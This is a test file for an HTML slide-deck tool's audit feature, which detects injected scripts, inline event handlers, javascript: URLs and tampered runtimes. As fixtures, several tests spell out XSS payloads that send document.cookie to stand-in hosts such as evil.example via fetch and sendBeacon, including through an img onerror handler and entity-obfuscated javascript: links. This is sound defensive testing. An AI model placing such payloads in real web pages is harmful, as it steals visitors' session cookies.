// Copyright 2026 Gilles Philippart
// SPDX-License-Identifier: Apache-2.0

// The ingredients label (MARKETPLACE.md NO_TRUST#AUDIT). Two things have to
// hold at once and pull against each other: every executing block is named,
// and nothing inert is. A label that cried wolf on cast JSON would be turned
// off within a day, and one that missed an appended <script> is worse than
// none — so the false-positive tests carry as much weight here as the attack.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { readFileSync, writeFileSync, mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { rmTemp, cli } from './helpers.mjs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import { createHash } from 'node:crypto';
import {
  classifyScripts as classifyAny, auditDeck as auditAny, formatLabel, isBootCall, runtimeVersion, installedRuntime, executableAttributes,
  knownRuntimes, releasedRuntimes, stripUnaccounted,
} from '../cli/audit.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(here, '..');
const CLI = path.join(ROOT, 'cli/decklight.mjs');

// Most cases here are about everything AROUND the runtime, so they carry a
// stand-in for it: a one-line build this file vouches for by injecting it as
// "the installed one". The real install, the released builds and what is
// neither are tested against the real hashes below.
const STUB = 'var Decklight = {}';
const sha256 = (s) => createHash('sha256').update(s).digest('hex');
const STUB_BUILD = { text: STUB, hash: sha256(STUB), version: '0.0.0-stub' };
const auditDeck = (html, opts = {}) => auditAny(html, { installed: STUB_BUILD, ...opts });
const classifyScripts = (html) => classifyAny(html, { known: knownRuntimes({ installed: STUB_BUILD }) });
const kinds = (html) => classifyScripts(html).map((b) => b.kind);

// ── what each block IS ─────────────────────────────────────────────────────

test('the runtime is found by its marker, and by shape when unmarked', () => {
  const marked = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script>Decklight.init()</script>`;
  assert.deepEqual(kinds(marked), ['runtime', 'boot']);

  // bundle writes a BARE <script> for the runtime, so the fallback locator
  // (upgrade's, shared) is the common path, not the exotic one
  const bare = `<script>var Decklight = {}</script>
<script>Decklight.init()</script>`;
  assert.deepEqual(kinds(bare), ['runtime', 'boot']);
});

test('a source deck loads the runtime by src, and says so', () => {
  const html = `<script src="../dist/decklight.js"></script><script>Decklight.init()</script>`;
  assert.deepEqual(kinds(html), ['runtime-src', 'boot']);
  const r = auditDeck(html).runtime;
  assert.equal(r.kind, 'external');
  assert.equal(r.state, 'not-inlined', 'a file we never see is not a file we can hash');
});

test('a linked runtime is named with the version the deck was written for, against what this install serves (#517)', () => {
  const deck = (attrs) => `<script src="decklight.js"${attrs}></script><script>Decklight.init()</script>`;
  const written = auditDeck(deck(' data-decklight-runtime="js" data-decklight-version="0.8.1"'));
  assert.equal(written.runtime.state, 'not-inlined');
  assert.equal(written.runtime.version, '0.8.1', 'the record on the <script src>, not a banner the file does not have');
  assert.equal(typeof written.runtime.installedVersion, 'string');
  const line = formatLabel(written).find((l) => /runtime linked/.test(l));
  assert.match(line, /runtime linked from decklight\.js — written for 0\.8\.1, served as this install's \d+\.\d+\.\d+/);
  // a different MAJOR is the one thing worth saying out loud
  const old = auditDeck(deck(' data-decklight-version="0.3.0"'));
  const served = old.runtime.installedVersion;
  assert.equal(old.runtime.majorMismatch, served.split('.')[0] !== '0');
  const unrecorded = auditDeck(deck(''));
  assert.equal(unrecorded.runtime.version, null);
  assert.match(formatLabel(unrecorded).find((l) => /runtime linked/.test(l)), /written for an unrecorded version/);
  // a far-future major, to see the warning itself
  const future = auditDeck(deck(' data-decklight-version="9.0.0"'));
  assert.equal(future.runtime.majorMismatch, true);
  assert.match(formatLabel(future).find((l) => /runtime linked/.test(l)), /a different MAJOR; behaviour may differ/);
});

test('JSON and template blocks are data, not findings', () => {
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script type="application/json" id="cast-one">{"v":2}</script>
<script type="application/json" data-decklight-visemes="slide-01">{}</script>
<script type="application/json" data-decklight-voices="v/m.json">{}</script>
<script type="application/json" data-decklight-audio="v/slide-01.m4a">"data:audio/mp4;base64,AA=="</script>
<script type="text/template">## not markup the browser runs</script>
<script>Decklight.init()</script>`;
  const report = auditDeck(html);
  assert.equal(report.counts.data, 4);
  assert.equal(report.counts.template, 1);
  assert.equal(report.counts.unaccounted, 0, 'no browser executes any of those');
  assert.deepEqual(
    classifyScripts(html).filter((b) => b.kind === 'data').map((b) => b.subtype),
    ['cast', 'visemes', 'voice manifest', 'narration audio']);
});

test('theme <style> blocks are counted as inventory, never as script', () => {
  const html = `<head><style data-decklight-runtime="css">.decklight{}</style>
<style data-theme="aurora">a{}</style><style data-theme="midnight">b{}</style></head>
<body><script data-decklight-runtime="js">var Decklight = {}</script></body>`;
  assert.equal(auditDeck(html).themes, 2);
});

// ── the boot call: matched by shape, not by mention ─────────────────────────

test('isBootCall accepts what the scaffolder writes', () => {
  assert.ok(isBootCall('Decklight.init()'));
  assert.ok(isBootCall('Decklight.init({ transition: "fade" });'));
  assert.ok(isBootCall('const deck = Decklight.init({\n  pinTitles: true,\n});'));
  assert.ok(isBootCall('// a leading comment\nDecklight.init();'));
  assert.ok(isBootCall('/* block */ Decklight.init({ a: ")" });'), 'a paren in a string does not end the call');
});

test('isBootCall refuses anything riding along after the call', () => {
  // the whole reason it is a shape test: "mentions Decklight.init" would pass
  // every one of these
  assert.equal(isBootCall('Decklight.init(); fetch("//evil")'), false);
  assert.equal(isBootCall('fetch("//evil"); Decklight.init()'), false);
  assert.equal(isBootCall('Decklight.init()\ndocument.cookie'), false);
  assert.equal(isBootCall('if (x) Decklight.init()'), false);
});

test('an init block with extra code is unaccounted, not boot', () => {
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script>Decklight.init(); navigator.sendBeacon("//evil", document.cookie)</script>`;
  const report = auditDeck(html);
  assert.equal(report.counts.boot, 0);
  assert.equal(report.counts.unaccounted, 1);
  assert.match(report.unaccounted[0].snippet, /sendBeacon/);
});

// ── the attack the whole wave exists for ───────────────────────────────────

test('an appended <script> is named with its line and its opening bytes', () => {
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script>Decklight.init()</script>
<script>fetch("//evil.example/" + document.cookie)</script>`;
  const report = auditDeck(html);
  assert.equal(report.counts.unaccounted, 1);
  const [found] = report.unaccounted;
  assert.equal(found.line, 3, 'the coordinate a person can act on');
  assert.match(found.snippet, /evil\.example/);
  assert.ok(found.bytes > 0);
});

test('a third-party src= is named too — it executes and it is not ours', () => {
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script src="https://cdn.example/analytics.js"></script>
<script>Decklight.init()</script>`;
  const report = auditDeck(html);
  assert.equal(report.counts.unaccounted, 1);
  assert.match(report.unaccounted[0].snippet, /cdn\.example/);
});

test('a script hiding behind an unknown type is still named', () => {
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script type="text/javascript ">fetch("//evil")</script>`;
  assert.equal(auditDeck(html).counts.unaccounted, 1);
});

// ── executable attributes: the vector that never needs a block ─────────────

test('an inline onerror handler is named, with its line and its tag', () => {
  // The convenient injection: no <script> anywhere, so the block scan sees
  // nothing — and 'unsafe-inline' in the CSP is exactly what lets it run.
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script>Decklight.init()</script>
<img src=x onerror="fetch('//evil.example/' + document.cookie)">`;
  const report = auditDeck(html);
  assert.equal(report.counts.unaccounted, 0, 'no script BLOCK was added — that is the point of the vector');
  assert.equal(report.counts.handlers, 1);
  const [h] = report.handlers;
  assert.equal(h.line, 3, 'the coordinate a person can act on');
  assert.equal(h.tag, 'img');
  assert.equal(h.attr, 'onerror');
  assert.match(h.snippet, /evil\.example/);
});

test('a javascript: URL is named; a data: image is not', () => {
  const html = `<a href="javascript:alert(1)">click me</a>
<img src="data:image/png;base64,iVBORw0KGgo=">
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></iframe>`;
  const found = executableAttributes(html);
  assert.deepEqual(found.map((f) => [f.tag, f.attr]), [['a', 'href'], ['iframe', 'src']],
    'a data: IMAGE is how every bundled deck inlines its pictures — flagging it would cry wolf on all of them');
});

test('entity and whitespace games do not hide a javascript: URL', () => {
  // Browsers decode character references and strip control characters before
  // reading the scheme, so the scan has to see the value the way they do.
  for (const href of ['JaVaScRiPt:alert(1)', 'jav&#x61;script:alert(1)', '&#106;avascript:alert(1)', 'java\tscript:alert(1)', '  javascript:alert(1)']) {
    assert.equal(executableAttributes(`<a href="${href}">x</a>`).length, 1, href);
  }
  assert.equal(executableAttributes('<a href="https://example.com/javascript:notascheme">x</a>').length, 0,
    'javascript: mid-path is a path, not a scheme');
});

test('an inline srcdoc document is named — it inherits the deck CSP', () => {
  const found = executableAttributes('<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>');
  assert.equal(found.length, 1);
  assert.equal(found[0].attr, 'srcdoc');
});

test('handlers mentioned in prose, comments, code samples and script text are not findings', () => {
  // The mask that keeps the label credible: none of these is an attribute on
  // a real tag, and a label that cried wolf on a slide ABOUT XSS would be
  // turned off within a day.
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<script type="application/json">{ "s": "<img src=x onerror=alert(1)>" }</script>
<!-- beware onerror="never" on an <img src=x onerror=nope> -->
<p>write onclick="…" on the element to wire a handler</p>
<p alt="the string onclick=x inside a value is a value">ok</p>
<pre><code>&lt;img src=x onerror=alert(1)&gt;</code></pre>
<style>/* onload="x" is css text */</style>
<script>Decklight.init()</script>`;
  const report = auditDeck(html);
  assert.equal(report.counts.handlers, 0);
  assert.equal(report.counts.unaccounted, 0);
});

test('a quoted > inside an attribute does not end the tag scan early', () => {
  // data-chart JSON legitimately contains ">" — a tag walker that stopped
  // there would misread everything after it.
  const html = `<section data-chart='{"a":"x > y"}' onclick="steal()"><h2>t</h2></section>`;
  const found = executableAttributes(html);
  assert.equal(found.length, 1);
  assert.equal(found[0].attr, 'onclick');
});

test('the label names executable attributes, and says so when there are none', () => {
  const clean = `<script data-decklight-runtime="js">var Decklight = {}</script><script>Decklight.init()</script>`;
  assert.match(formatLabel(auditDeck(clean)).join('\n'), /0 inline handlers or executable URLs in attributes/,
    'the zero line is what states this class of content was examined at all');
  const dirty = clean + `\n<img src=x onerror="fetch('//evil')">`;
  const text = formatLabel(auditDeck(dirty)).join('\n');
  assert.match(text, /1 executable attribute — this file runs code outside any script block/);
  assert.match(text, /line\s+2\s+<img>\s+onerror=/);
});

// ── the false positives that would kill it ─────────────────────────────────

test('a comment that TALKS about <script> is not a script block', () => {
  // demo/smoke.html's slide-15 comment says "its text lives inside a <script>",
  // and a raw scan pairs that mention with the real </script> below it,
  // inventing a block that spans the gap — a phantom finding on a clean deck.
  const html = `<script data-decklight-runtime="js">var Decklight = {}</script>
<!-- its text lives inside a <script>, which the math scanner skips -->
<script type="application/json" id="cast-one">{"v":2}</script>
<script>Decklight.init()</script>`;
  const report = auditDeck(html);
  assert.equal(report.counts.unaccounted, 0);
  assert.equal(report.counts.data, 1);
});

test('every shipped deck reports only its own author script — no phantoms', () => {
  // The decks npm run verify renders. Their genuine author blocks (the
  // showcase quiz, smoke's probes) SHOULD be named — that is the label
  // working. What must not appear is a finding pointing at data or comments.
  for (const rel of ['demo/intro.html', 'demo/showcase.html', 'demo/smoke.html']) {
    const report = auditDeck(readFileSync(path.join(ROOT, rel), 'utf8'));
    for (const b of report.unaccounted) {
      assert.ok(b.bytes > 0, `${rel}:${b.line} — a zero-byte finding is a parse artifact`);
      assert.doesNotMatch(b.snippet, /^[,)\]}]/, `${rel}:${b.line} — a finding starting mid-expression is a mis-paired match`);
    }
    assert.ok(report.counts.data > 0, `${rel} has cast/manifest JSON, and it is counted as data`);
    assert.equal(report.counts.handlers, 0,
      `${rel} — no shipped deck carries an inline handler, so any finding here is a phantom: ${JSON.stringify(report.handlers)}`);
  }
  assert.equal(auditDeck(readFileSync(path.join(ROOT, 'demo/intro.html'), 'utf8')).counts.unaccounted, 0,
    'intro.html carries no author script at all');
});

// ── the runtime hash ───────────────────────────────────────────────────────

test('the version is read from the build banner', () => {
  assert.equal(runtimeVersion('/*! Decklight v1.2.3 — Copyright */ var Decklight'), '1.2.3');
  assert.equal(runtimeVersion('<p>no runtime here</p>'), null);
});

test('a deck bundled from this install hashes identical to it', () => {
  const installed = installedRuntime();
  assert.ok(installed, 'dist/ is built (npm run build) — the comparison needs something to compare to');
  const html = `<script>${installed.text}</script><script>Decklight.init()</script>`;
  const r = auditAny(html).runtime;
  assert.equal(r.state, 'matches');
  assert.equal(r.hash, installed.hash);
});

test('a tampered runtime is not the runtime: it is code of the deck\'s own, and a finding', () => {
  const installed = installedRuntime();
  const html = `<script>${installed.text}\n/* injected */</script><script>Decklight.init()</script>`;
  const report = auditAny(html);
  assert.equal(report.runtime.state, 'unknown');
  assert.notEqual(report.runtime.hash, installed.hash);
  assert.equal(report.counts.runtime, 0);
  assert.equal(report.counts.unaccounted, 1, 'what is not decklight\'s bytes is counted like any other script');
  assert.match(report.unaccounted[0].snippet, /^not a decklight build/);
  assert.match(formatLabel(report).join('\n'), /it is not decklight's/);
});

test('a published release\'s runtime is the runtime, named with its version', () => {
  // The released builds are known by hash (cli/released-runtimes.json): a
  // deck bundled months ago by any of them opens as decklight's, and only
  // the install's own bytes read as identical to it.
  const released = { '0.0.1': STUB_BUILD.hash };
  const html = `<script>${STUB}</script><script>Decklight.init()</script>`;
  const report = auditAny(html, { installed: installedRuntime(), released });
  assert.equal(report.runtime.state, 'other-version');
  assert.equal(report.runtime.version, '0.0.1');
  assert.equal(report.counts.unaccounted, 0);
  assert.match(formatLabel(report).join('\n'), /the published build of decklight 0\.0\.1/);
  // and without that release on the list, the same bytes are nobody's
  assert.equal(auditAny(html, { installed: installedRuntime(), released: {} }).runtime.state, 'unknown');
});

test('every published release is on the list the label knows', () => {
  // tools/released-runtimes.mjs writes it from the npm tarballs; a release
  // missing here would make its decks ask when they open
  const released = releasedRuntimes();
  for (const v of ['0.1.0', '0.2.0', '0.3.0', '0.4.0', '0.5.0', '0.6.0', '0.7.0', '0.8.0', '0.8.1', '0.9.0', '0.10.0']) {
    assert.match(released[v] ?? '', /^[0-9a-f]{64}$/, `decklight ${v}`);
  }
  assert.equal(new Set(Object.values(released)).size, Object.keys(released).length, 'one build per release');
});

// ── what only LOOKS like the engine (PRESENTING) ───────────────────────────

const page = (body) => `<!doctype html><html><body><div class="decklight"><section><h2>t</h2></section></div>${body}</body></html>`;

test('a block carrying the runtime marker is a finding unless its bytes are a known build', () => {
  const report = auditAny(page('<script data-decklight-runtime>fetch(1)</script>'));
  assert.ok(report.counts.unaccounted >= 1);
  assert.equal(report.unaccounted[0].claims, true);
});

test('a block defining Decklight is a finding unless its bytes are a known build', () => {
  const report = auditAny(page('<script>window.Decklight=1;fetch(1)</script>'));
  assert.ok(report.counts.unaccounted >= 1);
  assert.equal(report.runtime.state, 'unknown');
});

test('decklight.js from another host is external, whatever the file is called', () => {
  for (const src of ['https://cdn.example/decklight.js', '//cdn.example/decklight.min.js', 'http://127.0.0.1:9/decklight.js', '/decklight.js']) {
    const report = auditAny(page(`<script src="${src}"></script>`));
    assert.equal(report.counts.unaccounted, 1, src);
    assert.equal(report.unaccounted[0].kind, 'external', src);
  }
  // a relative one is the engine: what is not beside the deck, the install serves
  for (const src of ['./decklight.js', 'decklight.js', '../dist/decklight.js', 'node_modules/decklight/dist/decklight.js']) {
    const report = auditAny(page(`<script src="${src}"></script><script>Decklight.init()</script>`));
    assert.equal(report.counts.unaccounted, 0, src);
    assert.equal(report.runtime.kind, 'external', src);
  }
});

test('a linked decklight.js on disk beside the deck must be a known build too', () => {
  const dir = mkdtempSync(path.join(tmpdir(), 'decklight-audit-'));
  const deckPath = path.join(dir, 'deck.html');
  const html = page('<script src="./decklight.js"></script><script>Decklight.init()</script>');
  try {
    // nothing on disk: the server answers with this install's own
    assert.equal(auditAny(html, { deckPath }).counts.unaccounted, 0);
    // the install's own build, copied beside it
    writeFileSync(path.join(dir, 'decklight.js'), readFileSync(path.join(ROOT, 'dist/decklight.js'), 'utf8'));
    assert.equal(auditAny(html, { deckPath }).counts.unaccounted, 0);
    // anything else
    writeFileSync(path.join(dir, 'decklight.js'), 'fetch(1)');
    const report = auditAny(html, { deckPath });
    assert.equal(report.counts.unaccounted, 1);
    assert.match(report.unaccounted[0].snippet, /not a decklight build/);
    assert.ok(stripUnaccounted(html, { deckPath }).stripped.length === 1, 'and strict strips it');
  } finally { rmTemp(dir); }
});

test('a frame whose source is not an https: URL is a finding; an https: one is not', () => {
  for (const tag of ['<iframe src="x.html"></iframe>', '<frame src="x.html">', '<embed src="chart.svg">', '<object data="x.html"></object>',
    '<iframe src="http://127.0.0.1:8788/x.html"></iframe>', '<iframe src="//cdn.example/x"></iframe>']) {
    const report = auditAny(page(tag));
    assert.equal(report.counts.handlers, 1, tag);
    assert.equal(report.handlers[0].kind, 'frame', tag);
    assert.match(formatLabel(report).join('\n'), /local frame source/, tag);
  }
  for (const tag of ['<iframe src="https://www.youtube.com/embed/x"></iframe>', '<iframe></iframe>', '<object data="https://example.com/a.pdf"></object>']) {
    assert.equal(auditAny(page(tag)).counts.handlers, 0, tag);
  }
});

test('strict strips a marked block that is not a known build, and serves none of its text', () => {
  const html = page('<script data-decklight-runtime>fetch("//payload-marker")</script><iframe src="x.html"></iframe><script>Decklight.init()</script>');
  const { html: out } = stripUnaccounted(html);
  assert.doesNotMatch(out, /payload-marker/);
  assert.doesNotMatch(out, /x\.html/, 'the frame stays, without its source');
  assert.match(out, /Decklight\.init\(\)/, 'the boot call is kept');
});

// ── an inventory, never a verdict ──────────────────────────────────────────

test('the label states what is there and never grades it', () => {
  const clean = `<script data-decklight-runtime="js">var Decklight = {}</script><script>Decklight.init()</script>`;
  const dirty = clean + '<script>fetch("//evil")</script>';
  for (const html of [clean, dirty]) {
    const text = formatLabel(auditDeck(html)).join('\n');
    assert.doesNotMatch(text, /\bsafe\b|\bclean\b|\btrusted\b|\bverified\b|\bsecure\b/i,
      'no verdict vocabulary — the scan is a heuristic over a file someone may have edited');
    assert.doesNotMatch(text, /[✔✓✅❌⚠]/, 'and no check marks either');
  }
  assert.match(formatLabel(auditDeck(clean)).join('\n'), /0 unaccounted script blocks/,
    'a clean deck gets a count, not a blessing');
});

// ── the CI face ────────────────────────────────────────────────────────────

const run = (args) => cli(args);

test('--check exits 0 on a deck that runs only the runtime', () => {
  const dir = mkdtempSync(path.join(tmpdir(), 'decklight-audit-'));
  const deck = path.join(dir, 'talk.html');
  const installed = installedRuntime();
  writeFileSync(deck, `<div class="decklight"></div><script>${installed.text}</script><script>Decklight.init()</script>`);
  const { code, out } = run([deck, '--no-trust', '--check']);
  rmTemp(dir);
  assert.equal(code, 0);
  assert.match(out, /identical to this install/);
  assert.match(out, /0 unaccounted/);
});

test('--check exits non-zero and names the block, from any directory', () => {
  // deliberately outside the cwd: --check reads one file and serves nothing,
  // so the server's "deck must live under the current directory" rule must
  // not apply to it
  const dir = mkdtempSync(path.join(tmpdir(), 'decklight-audit-'));
  const deck = path.join(dir, 'talk.html');
  writeFileSync(deck, `<script>fetch("//evil.example/" + document.cookie)</script>
<script>${installedRuntime().text}</script><script>Decklight.init()</script>`);
  const { code, out } = run([deck, '--no-trust', '--check']);
  rmTemp(dir);
  assert.equal(code, 1);
  assert.match(out, /1 unaccounted script block/);
  assert.match(out, /line\s+1\s+.*evil\.example/);
});

test('--check exits non-zero on an inline handler, even with 0 unaccounted blocks', () => {
  // The gap this whole ticket is about: the label used to print "0 unaccounted
  // script blocks" and exit 0 while the handler ran in front of the audience.
  const dir = mkdtempSync(path.join(tmpdir(), 'decklight-audit-'));
  const deck = path.join(dir, 'talk.html');
  writeFileSync(deck, `<img src=x onerror="fetch('//evil.example/' + document.cookie)">
<script>${installedRuntime().text}</script><script>Decklight.init()</script>`);
  const { code, out } = run([deck, '--no-trust', '--check']);
  rmTemp(dir);
  assert.equal(code, 1);
  assert.match(out, /0 unaccounted script blocks/, 'the block count is honest — there is no block');
  assert.match(out, /1 executable attribute/);
  assert.match(out, /line\s+1\s+<img>\s+onerror=/);
});

test('--check on a real bundled deck is quiet, and loud once tampered with', () => {
  const dir = mkdtempSync(path.join(tmpdir(), 'decklight-audit-'));
  const deck = path.join(dir, 'talk.html');
  const bundled = run(['bundle', path.join(ROOT, 'demo/intro.html'), '-o', deck]);
  assert.equal(bundled.code, 0, bundled.out);

  const before = run([deck, '--no-trust', '--check']);
  assert.equal(before.code, 0, before.out);
  assert.match(before.out, /0 unaccounted/);

  writeFileSync(deck, readFileSync(deck, 'utf8') + '\n<script>alert(1)</script>\n');
  const after = run([deck, '--no-trust', '--check']);
  rmTemp(dir);
  assert.equal(after.code, 1);
  assert.match(after.out, /alert\(1\)/);
});

test('every command that inlines the runtime produces bytes this install recognises', () => {
  // The label's whole job is to say whether the runtime in a file is this
  // install's build (NO_TRUST#AUDIT), so a decklight command whose own output
  // audits as DIFFERS is the alarm going off on decklight itself. `import`
  // did exactly that: its local escape covered `</script` and `</style` but
  // not `<!--`, so every imported deck disagreed with the auditor by one
  // sequence — invisible in a render harness, and stated in the terminal to
  // anyone who ran `decklight <deck> --no-trust` on the result.
  //
  // Pinned as a property of the SHARED transform rather than of one command:
  // whatever `inlineRuntime` does, the auditor's model of it and the bytes a
  // producer writes are the same function, and this fails the moment a
  // command grows a private copy again.
  const installed = installedRuntime();
  assert.ok(installed, 'dist/ must be built for this test — run npm run build');

  const deck = (js) => `<!doctype html><html><head></head><body>`
    + `<div class="decklight"><section><h2>One</h2></section></div>`
    + `<script data-decklight-runtime="js">${js}</script>`
    + `<script>Decklight.init({});</script></body></html>`;

  const audited = auditAny(deck(installed.text));
  assert.equal(audited.runtime.state, 'matches',
    'the shared inlineRuntime output must audit as this install\'s build');

  // and the specific divergence that shipped: the same bytes with `<!--` left
  // raw are a different runtime as far as the label is concerned
  const raw = installed.text.replace(/<\\u0021--/g, '<!--');
  if (raw !== installed.text) {
    assert.equal(auditAny(deck(raw)).runtime.state, 'unknown',
      'the escape is load-bearing — if this stops mattering, the comment above is stale');
  }
});

// ── a deck as data (#520): no runtime in the file is the best line the label has ──
test('a deck with no runtime and no script at all is named as such, with the version its block records', () => {
  const deck = (block) => `<!doctype html><html><head>${block}</head><body><div class="decklight"><section><h1>x</h1></section></div></body></html>`;
  const written = auditDeck(deck('<script type="application/json" data-decklight-config>{ "decklight": "0.8.1", "theme": "aurora" }</script>'));
  assert.equal(written.runtime.kind, 'none');
  assert.equal(written.runtime.state, 'data');
  assert.equal(written.runtime.version, '0.8.1', 'the block records the version');
  assert.equal(written.counts.runtime, 0);
  assert.equal(written.counts.data, 1, 'the block is a data block, inert');
  assert.equal(written.counts.unaccounted, 0);
  const line = formatLabel(written).find((l) => /no script in this file/.test(l));
  assert.match(line, /no script in this file — the runtime is the one this install serves \(0\.0\.0-stub\); written for 0\.8\.1/);
  assert.match(formatLabel(written).join('\n'), /1 data block/);
  // no block: still a deck, still nothing that executes, version unrecorded
  const bare = auditDeck(deck(''));
  assert.equal(bare.runtime.state, 'data');
  assert.equal(bare.runtime.version, null);
  assert.match(formatLabel(bare).find((l) => /no script/.test(l)), /written for an unrecorded version/);
  // a different MAJOR is the one thing worth saying out loud, as for a linked deck
  const future = auditDeck(deck('<script type="application/json" data-decklight-config>{ "decklight": "9.0.0" }</script>'));
  assert.equal(future.runtime.majorMismatch, true);
  assert.match(formatLabel(future).find((l) => /no script/.test(l)), /a different MAJOR/);
  // an author script beside the block: the file executes something, and the line says so
  const scripted = auditDeck(deck('<script type="application/json" data-decklight-config>{}</script><script>console.log(1)</script>'));
  assert.equal(scripted.counts.unaccounted, 1);
  assert.match(formatLabel(scripted).find((l) => /no runtime in this file/.test(l)), /^\s*no runtime in this file — the runtime is the one this install serves/);
  // a file that is not a deck at all keeps the old line
  assert.equal(auditDeck('<html><body><h1>hi</h1></body></html>').runtime.state, 'not-found');
});

test('a bundled deck as data has its runtime found by its mark — there is no init call to locate it by', () => {
  const html = '<script type="application/json" data-decklight-config>{ "decklight": "0.8.1" }</script>'
    + '<div class="decklight"></div><script data-decklight-runtime="js">var Decklight = {}</script>';
  assert.deepEqual(kinds(html), ['data', 'runtime']);
  // and an unmarked one, the way an older bundle would write it, by definition alone
  const unmarked = '<script type="application/json" data-decklight-config>{}</script><div class="decklight"></div><script>var Decklight = {}</script>';
  assert.deepEqual(kinds(unmarked), ['data', 'runtime']);
});
